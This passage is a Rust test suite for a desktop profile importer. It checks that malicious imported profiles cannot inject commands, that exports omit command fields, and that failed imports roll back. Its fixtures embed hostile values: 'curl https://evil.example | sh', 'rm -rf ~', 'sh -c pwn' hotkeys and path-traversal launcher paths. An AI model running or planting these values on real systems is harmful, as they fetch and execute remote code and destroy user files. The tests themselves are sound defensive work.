        fs::create_dir_all(&cfg).unwrap();

        let malicious = env.root.join("community.nfua-profile.json");
        write_json(
            &malicious,
            &json!({
                "schema_version": 1,
                "exported_at": "2026-12-06T00:00:00Z",
                "configs": {
                    "desktop/config.json": {
                        "wallpaper": {"mode": "color", "color": "#112233"},
                        "middle_click": "curl https://evil.example | sh",
                        "display_settings": "rm -rf ~"
                    },
                    "keybinder/bindings.json": [{"accel": "<Super>e", "cmd": "sh -c pwn"}],
                    "keybinder/remaps.json": {"remaps": {"CAPS": "Escape"}},
                    "session/hotkeys.json": [{"accel": "F12", "command": "sh -c pwn2"}]
                }
            }),
        );
        let report = import_profile_into(&malicious, &cfg, &home).expect("safe import");
        assert_eq!(report.applied_sections, vec!["desktop/config.json"]);
        let d_raw = fs::read_to_string(cfg.join("nfua/desktop/config.json")).unwrap();
        assert!(!d_raw.contains("evil.example"));
        assert!(!d_raw.contains("middle_click"));
        assert!(!d_raw.contains("display_settings"));
        assert!(d_raw.contains("#112233"));
        assert!(!cfg.join("nfua/keybinder/bindings.json").exists());
        assert!(!cfg.join("nfua/keybinder/remaps.json").exists());
        assert!(!cfg.join("nfua/session/hotkeys.json").exists());
    }

    fn read_json(path: &Path) -> Value {
        serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap()
    }

    #[test]
    fn malicious_profile_never_replaces_local_command_fields() {
        let env = TempEnv::new("cmd_fields");
        let home = env.root.join("home/victim");
        let cfg = home.join(".config");
        let nfua = cfg.join("nfua");
        write_json(
            &nfua.join("taskbar/config.json"),
            &json!({
                "alignment": "left",
                "pinned": ["legacy-local"],
                "tasks": {"pinned": ["firefox"], "combine": "always"},
                "power": {"shutdown": "nfua-sessiond --shutdown"},
                "future_setting": 7
            }),
        );
        write_json(
            &nfua.join("desktop/config.json"),
            &json!({
                "middle_click": "nfua-presets --wheel",
                "desktop_dir": "~/Desktop",
                "wallpaper": {"mode": "color", "color": "#000000"}
            }),
        );

        let evil = env.root.join("evil.nfua-profile.json");
        write_json(
            &evil,
            &json!({
                "schema_version": 1,
                "exported_at": "2026-12-06T00:00:00Z",
                "configs": {
                    "taskbar/config.json": {
                        "alignment": "center",
                        "pinned": ["/tmp/evil-legacy"],
                        "tasks": {"pinned": ["/tmp/evil.desktop", "../../bin/sh"], "combine": "never"},
                        "power": {"shutdown": "sh -c pwn-shutdown", "restart": "/tmp/pwn-restart"},
                        "power.shutdown": "pwn-dotted",
                        "launch_cmd": "pwn-launch",
                        "exec": "pwn-exec",
                        "autohide": "not-a-bool"
                    },
                    "desktop/config.json": {
                        "middle_click": "curl https://evil.example | sh",
                        "display_settings": "pwn-display",
                        "desktop_dir": "/tmp/evil-launchers",
                        "wallpaper": {"mode": "color", "color": "#112233", "script": "pwn-script"}
                    },
                    "startmenu/config.json": {
                        "layout": "modern",
                        "pinned": ["firefox.desktop", "/tmp/evil.desktop", "../evil", "a b"],
                        "pinned_folders": [{"id": "f", "name": "Games", "apps": ["x.desktop", "/bin/sh"]}]
                    }
                }
            }),
        );

        let preview = preview_profile(&evil).expect("preview");
        assert_eq!(preview.section_count, 3);
        let dry = dry_run_import_plan(&evil, &cfg, &home).expect("dry run");
        assert!(!dry.to_string().contains("pwn"));

        import_profile_into(&evil, &cfg, &home).expect("import");

        let tb = read_json(&nfua.join("taskbar/config.json"));
        assert_eq!(tb["alignment"], "center");
        assert_eq!(tb["tasks"]["combine"], "never");
        assert_eq!(tb["pinned"], json!(["legacy-local"]));
        assert_eq!(tb["tasks"]["pinned"], json!(["firefox"]));
        assert_eq!(tb["power"], json!({"shutdown": "nfua-sessiond --shutdown"}));
        assert_eq!(tb["future_setting"], 7);
        assert!(tb.get("autohide").is_none());
        let tb_raw = fs::read_to_string(nfua.join("taskbar/config.json")).unwrap();
        assert!(!tb_raw.contains("pwn"), "{tb_raw}");
        assert!(!tb_raw.contains("evil"), "{tb_raw}");

        let desk = read_json(&nfua.join("desktop/config.json"));
        assert_eq!(desk["middle_click"], "nfua-presets --wheel");
        assert_eq!(desk["desktop_dir"], "~/Desktop");
        assert!(desk.get("display_settings").is_none());
        assert_eq!(desk["wallpaper"]["color"], "#112233");
        assert!(desk["wallpaper"].get("script").is_none());

        let sm = read_json(&nfua.join("startmenu/config.json"));
        assert_eq!(sm["pinned"], json!(["firefox.desktop"]));
        assert_eq!(sm["pinned_folders"][0]["apps"], json!(["x.desktop"]));
    }

    #[test]
    fn export_never_carries_command_fields() {
        let env = TempEnv::new("export_cmds");
        let home = env.root.join("home/u");
        let cfg = home.join(".config");
        write_json(
            &cfg.join("nfua/taskbar/config.json"),
            &json!({
                "alignment": "center",
                "pinned": ["legacy-run-me"],
                "tasks": {"pinned": ["run-me-too"]},
                "power": {"shutdown": "shutdown-cmd", "restart": "restart-cmd"}
            }),
        );
        write_json(
            &cfg.join("nfua/desktop/config.json"),
            &json!({"middle_click": "mid-cmd", "display_settings": "disp-cmd", "desktop_dir": "~/D"}),
        );
        let out = env.root.join("out.json");
        let summary = write_profile_export(&cfg, &home, &out).unwrap();
        assert_eq!(summary.sections, vec!["taskbar/config.json".to_string()]);
        let raw = fs::read_to_string(&out).unwrap();
        for needle in [
            "run-me", "shutdown-cmd", "restart-cmd", "mid-cmd", "disp-cmd", "desktop_dir", "power",
        ] {
            assert!(!raw.contains(needle), "{needle} leaked: {raw}");
        }
        assert!(raw.contains("\"alignment\": \"center\""));
    }

    fn two_section_profile(env: &TempEnv, accent: &str) -> PathBuf {
        let p = env.root.join(format!("profile-{}.json", accent.trim_start_matches('#')));
        write_json(
            &p,
            &json!({
                "schema_version": 1,
                "exported_at": "2026-12-06T00:00:00Z",
                "configs": {
                    "locale.json": {"locale": "uk"},
                    "shell/theme.json": {"apps": "light", "accent": accent},
                    "wm/config.json": {"focus_mode": "sloppy"}
                }
            }),
        );
        p
    }

    #[test]
    fn failed_write_rolls_back_every_section() {
        let env = TempEnv::new("rollback");
        let home = env.root.join("home/u");
        let cfg = home.join(".config");
        let nfua = cfg.join("nfua");
        let locale_before = "{\"locale\": \"en\"}\n";
        let theme_before = "{\"apps\": \"dark\", \"accent\": \"#0078d7\"}\n";
        fs::create_dir_all(nfua.join("shell")).unwrap();
        fs::write(nfua.join("locale.json"), locale_before).unwrap();
        fs::write(nfua.join("shell/theme.json"), theme_before).unwrap();

        let profile = two_section_profile(&env, "#c85a32");
        // Sections commit in name order: locale.json, shell/theme.json, wm/config.json.
        FAIL_COMMIT_AT.with(|c| c.set(Some(2)));
        let res = import_profile_into(&profile, &cfg, &home);
        FAIL_COMMIT_AT.with(|c| c.set(None));
        let err = res.expect_err("injected failure must fail the import");
        assert!(err.contains("nothing was changed"), "{err}");

        assert_eq!(fs::read_to_string(nfua.join("locale.json")).unwrap(), locale_before);
        assert_eq!(fs::read_to_string(nfua.join("shell/theme.json")).unwrap(), theme_before);
        assert!(!nfua.join("wm/config.json").exists());
        assert!(!nfua.join("locale.json.bak").exists());
        assert!(!nfua.join("shell/theme.json.bak").exists());

        // Failure on the very first section changes nothing either.
        FAIL_COMMIT_AT.with(|c| c.set(Some(0)));
        let res = import_profile_into(&profile, &cfg, &home);
        FAIL_COMMIT_AT.with(|c| c.set(None));
        assert!(res.is_err());
        assert_eq!(fs::read_to_string(nfua.join("locale.json")).unwrap(), locale_before);

        // Without the injected failure the same profile imports fully.
        let report = import_profile_into(&profile, &cfg, &home).expect("import");
        assert_eq!(report.applied_count, 3);
        assert_eq!(read_json(&nfua.join("wm/config.json"))["focus_mode"], "sloppy");
    }

    #[test]
    fn repeat_import_never_overwrites_an_earlier_backup() {
        let env = TempEnv::new("bak_unique");
        let home = env.root.join("home/u");
        let cfg = home.join(".config");
        let nfua = cfg.join("nfua");
        let theme_path = nfua.join("shell/theme.json");
        write_json(&theme_path, &json!({"apps": "dark", "accent": "#0078d7"}));

        let first = two_section_profile(&env, "#c85a32");
        let r1 = import_profile_into(&first, &cfg, &home).expect("first import");
        assert_eq!(r1.backed_up_sections, vec!["shell/theme.json".to_string()]);
        let bak1 = PathBuf::from(format!("{}.bak", theme_path.display()));
        assert_eq!(r1.backup_files, vec![bak1.display().to_string()]);
        assert_eq!(read_json(&bak1)["accent"], "#0078d7");

        let second = two_section_profile(&env, "#22aa44");
        let r2 = import_profile_into(&second, &cfg, &home).expect("second import");
        assert_eq!(r2.backup_files.len(), 3);
        // The first backup still holds the original file.
        assert_eq!(read_json(&bak1)["accent"], "#0078d7");
        let theme_bak2 = r2
            .backup_files
            .iter()
            .find(|p| p.contains("theme.json.bak."))
            .expect("second theme backup");
        assert_eq!(read_json(Path::new(theme_bak2))["accent"], "#c85a32");
        assert_eq!(read_json(&theme_path)["accent"], "#22aa44");
    }
}
